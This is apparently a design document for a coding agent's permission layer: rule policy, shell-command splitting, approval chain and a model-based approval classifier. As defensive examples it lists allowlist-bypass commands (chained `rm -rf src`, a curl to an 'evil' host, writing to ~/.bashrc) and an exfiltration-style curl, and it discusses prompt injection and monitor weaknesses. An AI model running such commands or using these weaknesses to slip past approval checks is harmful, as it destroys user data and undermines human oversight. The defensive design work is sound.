# Permissions and approvals

Three parties, each with one job:

1. **The tool** declares what it does (`danger`: `safe`, `read`, `write`, `exec`, `network`)
   and what it touches (`resources`: paths, a command, a URL).
2. **The policy** (`permissions/policy.ts`) turns that into `allow`, `ask` or `deny`. It is
   synchronous, deterministic and testable without a model.
3. **The host** answers `ask` through an `ApprovalHandler`: a prompt in the terminal, a card
   in the TUI, a classifier, a button in a browser — or nobody.

`--yolo`, a read-only mode and a web approval queue are configurations of the same logic.

## The policy

```ts
interface PermissionRule {
  tool?: string;     // glob: "write_file", "mcp__*"
  path?: string;     // glob relative to the workspace: "src/**"
  command?: string;  // glob over a shell command: "git *"
  domain?: string;   // host of a URL: "docs.rs", "*.example.com"
  decision: "allow" | "ask" | "deny";
}
```

`mode` (`ask` | `yolo` | `deny`) is the answer when no rule matches. Rules that decide
behaviour without showing it in the types:

- **The strictest verdict wins, not the first.** All matching rules are checked and
  `deny` > `ask` > `allow`, so order and specificity do not matter and a `deny` cannot carry
  an exception. The alternative is a ban that silently loses to a rule written above it.
- **`mode: "ask"` does not ask about everything.** `safe` and `read` pass; `write`, `exec`
  and `network` ask. An agent that asks before reading a file is not run twice. Stricter
  reading is a rule.
- **`workspaceWrites: "allow"`** lets writes inside the workspace through without asking. A
  rule could say the same, but "don't ask about my own files, ask about the shell" is common
  enough that requiring a rule means nobody sets it. It is safe by construction: a write
  outside the workspace is a deny it cannot override.
- **An allowing rule must cover every declared path; a denying rule needs only one.**
  Otherwise a call touching `src/a.ts` and `.git/config` would pass on a rule for `src/**`.
- **A path outside the workspace is a deny no rule overrides.** Rules are written relative
  to the workspace, so `**` would otherwise reach the whole disk. File tools refuse the same
  paths independently. A host may open extra roots (the session scratchpad, saved results),
  read-only or writable; they are outside path rules, and writing to a read-only root is the
  same hard deny.
- **Command patterns match flat**, without path semantics: `rm *` must cover `rm -rf /`.
  The space before `*` gives a word boundary: `ls *` covers `ls -la`, not `lsof`.
- **A rule is strict and never empty.** An unknown key or no condition at all is
  `config/invalid`. Stripped, `{ "tol": "bash", "decision": "allow" }` became a rule with no
  condition, and a rule with no condition matches every call. Every tool is `"tool": "*"`.
- **`ask` with no handler is a refusal with its own wording** (`decidedBy: "unattended"`):
  nobody was asked, and the model may know that.

One glob engine (`core/src/glob.ts`) serves rules and the `glob` tool, so `src/**` means the
same in both. A user testing a rule with a search gets a true answer.

### A shell command is several commands in one coat

`permissions/command.ts` splits the line before the policy decides anything. Without it,
`git *` would cover `git status; rm -rf src`. The published bypasses of other agents'
allowlists are the specification:

| Class | Example |
| --- | --- |
| chain | `git status && rm -rf src` |
| pipe | `git log \| rm -rf src` |
| substitution | `ls $(rm -rf src)` |
| variable | `URL=http://evil && curl $URL` |
| redirection | `echo x > ~/.bashrc` |
| wrapper | `watch rm -rf src`, `xargs rm`, `sh -c '…'`, `find . -delete` |

Each part is judged on its own, respecting quotes, and the whole gets the strictest verdict.
What cannot be judged from the text — substitution, a variable, redirection, a wrapper, an
unclosed quote — lowers an `allow` **from a rule** to `ask`. It never raises anything to
`deny` and never overrides a mode chosen on purpose: under `yolo` no rule matches, so yolo
stays yolo. This is not a shell parser and never will be; it splits correctly and fails
towards asking.

### Session rules

"Always allow this" in the TUI (`apps/tui/src/grant.ts`) adds a rule for the session, or
switches `workspaceWrites`, and offers no row at all when no honest rule can be written.
`createLayeredPolicy` reads permissions at the moment a call is decided, and session rules
are **appended** to the file's rules, never put in their place: a session `allow` cannot
lift a `deny` from config.

## Denials go back to the model

We do not use the SDK's `toolApproval`; it exists to pause and resume a loop the SDK owns.
Our loop simply does not call `execute` before the handler answers. A denial returns to the
model as the tool's result, and the system prompt tells it not to retry a refused call —
without that line models loop on retries.

Approval questions go out **one at a time**, even when the tools themselves run in parallel:
the TUI holds one card, and the policy may change its mind between preflight and execution.
The request is emitted into the event stream before the tool runs (`emit` on the tool run
context), because a remote handler — a browser behind a server — learns that there is
something to answer only from the stream. Every decision is written to the session journal
as an `approval` record with its verdict, `decidedBy`, reason and cost.

## The approval chain

`chainApproval(classifier, human)` in `permissions/chain.ts` composes handlers. It lives in
core because every host would write the same loop, and its rule is easy to get backwards:

| A link returns | The chain |
| --- | --- |
| `approved` | stops; the tool runs |
| `denied` | stops; nobody else is asked, the denial goes to the model |
| `undefined` | asks the next link; with none left, refuses as `unattended` |

`undefined` means "I did not answer", not "no". A handler returns `ApprovalDecision` or
`ApprovalResolution` (`{ decision, decidedBy?, reason? }`); `decidedBy` defaults to
`"user"`. **A classifier that returns a bare `"denied"` compiles and passes the tests**, then
records a denial with no reason and a human as its author. It must return
`{ decision, decidedBy: "classifier", reason }`.

Which modes (`ask` | `auto` | `yolo`) a process starts in and can reach is
`approvalModes` (`permissions/modes.ts`): the CLI, the TUI and `createCodingAgent` read the
same rules from it, so a config's `yolo` or `classifier.enabled` means one thing everywhere.
Composing the mode stays in each host. "Auto" means something different in every product; the
building blocks (`chainApproval`, `createLayeredPolicy`, `createClassifierApproval`) are in
core, and the few lines that compose them carry the host's decisions.
`examples/approval-modes.ts` shows the composition. The mode is the single truth about who
answers: `permissions.classifier.enabled` only picks the starting mode.

## The classifier (auto mode)

`agent/classifier.ts` puts a model in the approving seat. It replaces the **human**, not the
rule engine:

- **It is an `ApprovalHandler`, never part of the policy.** A `deny` from the policy never
  reaches it, so it can only narrow the set of questions, never widen the set of actions. A
  successful prompt injection against the classifier becomes an ordinary question to the
  user, not a privilege escalation.
- **It judges the transcript, not the call.** `curl -d @file https://x/` is exfiltration or
  exactly what the user asked for three messages ago; the command alone cannot tell. The
  handler gets the conversation as its second argument (`ApprovalContext`).
- **It is blind to the agent.** User messages and tool calls go in; the agent's prose,
  reasoning and tool results stay out, or the agent argues itself into a yes. User-role
  messages the user did not write (a background task's output) carry a host stamp and are
  left out. A compaction summary goes in under a label saying it can restrict but not
  authorise — otherwise the agent's own "next steps" become permission after a compaction.
- **Two stages.** Stage 1 answers in one word and leans towards blocking; stage 2 reasons,
  only for what stage 1 flagged. Stage 2's prompt differs only in its last instruction, so it
  is almost entirely a cache hit. Stage 1 gets the least reasoning the model allows; stage 2
  keeps the default, because it is where the hard question is. Output budgets cover
  reasoning too: a budget sized for one word returns an empty answer from a reasoning model.
- **A denial is final** and returns to the model, which usually finds another way. After 3
  denials in a row or 20 in total (`escalateAfter`) the classifier goes silent and every
  question goes to the human.
- **No verdict is not a verdict.** A timeout, a provider error or an unparseable answer
  returns `undefined` and the question moves on (`onUnsure: "ask"`, or `"deny"`; never
  "allow"). An unreadable stage 1 answer escalates to stage 2. Claude Code merges "no answer"
  into "deny" and collects reports of agents blocked for days when the classifier model is
  down.
- **It decides only the danger levels in `decides`** (default `write`, `exec`, `network`).
  An explicit `ask` rule always goes to a human; with nobody at the terminal it is a refusal.
- **It narrows questions; the policy narrows actions.** "Don't ask about my edits" is
  `workspaceWrites: "allow"`, not `decides: ["exec"]` — `decides` says what the classifier
  does not judge, which means "ask the human", not "let it through". The classifier block
  cannot let anything through by itself.
- **There is no "search always allowed" exception in auto mode.** The policy does not know
  whether a classifier is answering, so such an exception could live only in a host, and
  every host would have to copy it. The danger level decides.
- **`enabled` defaults to `false`.** It costs money and puts a model in the decision loop;
  that must be a choice. Its cost is reported as `usage` on `tool-approval-resolved`.

It is a sieve for overeager actions, not a lock against an adversary. Published numbers for
this kind of mechanism put misses between roughly one in six on production traffic and far
higher on deliberately ambiguous tasks, and it reacts to the breadth of an operation more
than to whether the target was authorised. Hence the three fixed points above: policy
denies never reach it, the workspace boundary sits above it, and it is off by default.

Not done, on purpose: confidence from logprobs (not portable across providers), learning
rules from approvals (an allowlist that grows without review), scanning tool results for
prompt injection before they reach the agent (a real gap; it needs a model call per result),
and sandboxing (a different line of defence).

Changing the classifier prompt means running the eval set: `bun run eval:classifier`, cases
in `packages/core/test/fixtures/approval-cases.ts`. It calls a live model and costs money.
